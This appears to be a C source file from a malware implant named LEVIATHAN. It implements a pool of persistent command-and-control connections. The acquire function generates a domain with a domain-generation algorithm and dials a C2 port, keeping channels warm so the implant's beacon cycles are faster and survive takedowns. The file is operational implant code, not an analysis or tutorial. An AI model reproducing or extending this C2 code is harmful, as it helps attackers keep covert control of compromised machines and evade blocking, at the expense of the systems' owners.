/*
 * LEVIATHAN — CHANNEL POOL
 *
 * Implements the contract declared in include/network.h:
 *   NetChannel g_net_pool[NET_POOL_SIZE];
 *   u32       g_net_pool_count;
 *   int   net_pool_acquire  (Protocol p, NetChannel **out);
 *   void  net_pool_release  (NetChannel *ch);
 *   void  net_pool_close_all(void);
 *
 * Replaces the per-call open+close+connect pattern that the old
 * net_main.c::lv_connect_protocol used, which cost up to a 5s dial
 * penalty per transport per beacon cycle.
 *
 * Slot lifecycle:
 *   DOWN  -- acquire() -->  dial_if_stale()  --> UP
 *   UP    -- send/recv success --> release() (stays warm)
 *   UP    -- send/recv failure --> close slot, set msgs=0
 *
 * Slot allocation is freed on close with slot.sock = INVALID_SOCKET.
 * One warm connection per protocol — so we can carry up to
 * NET_POOL_SIZE simultaneous transports on a host. Threading:
 * single-threaded today — no locks.
 */

#include "../include/leviathan.h"
#include "../include/network.h"
#include "transport.h"

NetChannel g_net_pool[NET_POOL_SIZE];
u32       g_net_pool_count = 0;

#define NET_POOL_TTL_MS  60000ULL   /* re-dial after 60s idle */

static u64 lv_now_ms(void) { return GetTickCount64(); }

static int pool_slot_is_live(const NetChannel *c)
{
    return c && c->sock != INVALID_SOCKET;
}

static void pool_slot_close(NetChannel *c)
{
    if (!c) return;
    if (pool_slot_is_live(c)) closesocket(c->sock);
    c->sock         = INVALID_SOCKET;
    c->established  = 0;
    c->last_recv    = 0;
    c->msgs_in      = 0;
    c->msgs_out     = 0;
}

int net_pool_acquire(Protocol p, NetChannel **out)
{
    NetChannel *slot = NULL;
    const struct Transport *t;
    NetEndpoint ep;
    u64  now;
    u32  i;

    if (!out) return 0;
    *out = NULL;

    t = net_transport_get(p);
    if (!t) return 0;

    /* Find existing slot for this proto, else a free one. */
    for (i = 0; i < g_net_pool_count; i++) {
        if (g_net_pool[i].proto == (u8)p) { slot = &g_net_pool[i]; break; }
    }
    if (!slot) {
        if (g_net_pool_count >= NET_POOL_SIZE) return 0;
        slot = &g_net_pool[g_net_pool_count++];
        slot->sock  = INVALID_SOCKET;
        slot->proto = (u8)p;
    }

    now = lv_now_ms();

    /* If the channel is dead or stale, (re-)dial. */
    if (!pool_slot_is_live(slot) ||
        (now - slot->last_recv) > NET_POOL_TTL_MS) {
        char dga[64];
        extern void lv_dga_generate(char *domain, u32 max_len);
        SOCKET s;

        pool_slot_close(slot);

        memset(&ep, 0, sizeof(ep));
        lv_dga_generate(dga, sizeof(dga) - 1);
        ep.host       = dga;
        ep.port       = LV_C2_PORT;
        ep.timeout_ms = 5000;

        if (t->dial)
            s = t->dial(&ep);
        else
            s = net_dial_tcp(&ep);   /* transports.c primitive */

        if (s == INVALID_SOCKET) return 0;
        slot->sock         = s;
        slot->established  = now;
        slot->last_recv    = now;
        slot->msgs_in      = 0;
        slot->msgs_out     = 0;
    }

    *out = slot;
    return 1;
}

void net_pool_release(NetChannel *ch)
{
    /* Slot stays warm; just refresh the idle timer so it doesn't get
     * torn down by the staleness check on the next acquire. */
    if (!ch) return;
    ch->last_recv = lv_now_ms();
}

void net_pool_close_all(void)
{
    u32 i;
    for (i = 0; i < g_net_pool_count; i++)
        pool_slot_close(&g_net_pool[i]);
    g_net_pool_count = 0;
}
